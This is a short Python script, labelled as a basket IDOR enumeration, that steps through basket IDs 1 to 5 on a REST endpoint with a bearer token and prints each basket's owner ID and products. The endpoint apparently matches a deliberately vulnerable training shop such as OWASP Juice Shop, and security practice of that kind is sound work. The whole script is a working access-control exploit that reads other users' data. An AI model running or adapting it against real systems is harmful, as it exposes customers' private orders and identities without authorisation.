import requests

BASE_URL = "https://herokuapp.com"
BEARER_TOKEN = "YOUR_JWT_TOKEN_HERE"

headers = {
    "Authorization": f"Bearer {BEARER_TOKEN}",
    "Accept": "application/json"
}

print("[*] Starting Basket IDOR Enumeration...\n")
for basket_id in range(1, 6):
    url = f"{BASE_URL}/rest/basket/{basket_id}"
    response = requests.get(url, headers=headers)
    if response.status_code == 200:
        data = response.json().get("data", {})
        print(f"[+] Basket ID {basket_id} (Owner UserId: {data.get('UserId')}) -> Items: {[p.get('name') for p in data.get('Products', [])]}")
    else:
        print(f"[-] Basket ID {basket_id} -> Status: {response.status_code}")

